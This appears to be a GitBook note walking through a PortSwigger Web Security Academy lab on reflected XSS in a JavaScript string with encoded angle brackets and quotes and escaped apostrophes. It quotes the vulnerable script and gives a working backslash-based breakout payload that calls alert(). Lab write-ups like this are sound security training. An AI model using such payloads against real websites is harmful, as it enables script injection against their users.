---
description: >-
  XSS in a JavaScript String with Encoded Angle Brackets, Encoded Double Quotes, and Escaped Apostrophe notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS in a JavaScript String with Encoded Angle Brackets, Encoded Double Quotes, and Escaped Apostrophe

### Reflected XSS Into a JavaScript String with Angle Brackets and Double Quotes HTML-encoded and Single Quotes Escaped

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-double-quotes-encoded-single-quotes-escaped" %}

This lab contains a reflected XSS vulnerability: the search value is inserted into a JavaScript string. `<`/`>` and double quotes are HTML-encoded, and single quotes are escaped. Target: Get out of the JavaScript string and call `alert()`.

Extract from the observed script

```javascript
var searchTerms = '&lt;/h1&gt;\'';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
```

Observed constraints

* Simple apostrophe is escaped (`\'`).

```javascript
test'
```

<figure><img src="../../.gitbook/assets/{4A8285C4-E127-4A31-B16D-7585B4A66062}.png" alt=""><figcaption></figcaption></figure>

Payload fourni

<figure><img src="../../.gitbook/assets/{458F802C-E1B8-4962-AF17-F842E3C54CCC}.png" alt=""><figcaption></figcaption></figure>

```javascript
test\'+alert(0);//
```

<figure><img src="../../.gitbook/assets/{1A7C064C-CA1F-47FB-8B28-EC859349B43F}.png" alt=""><figcaption></figcaption></figure>
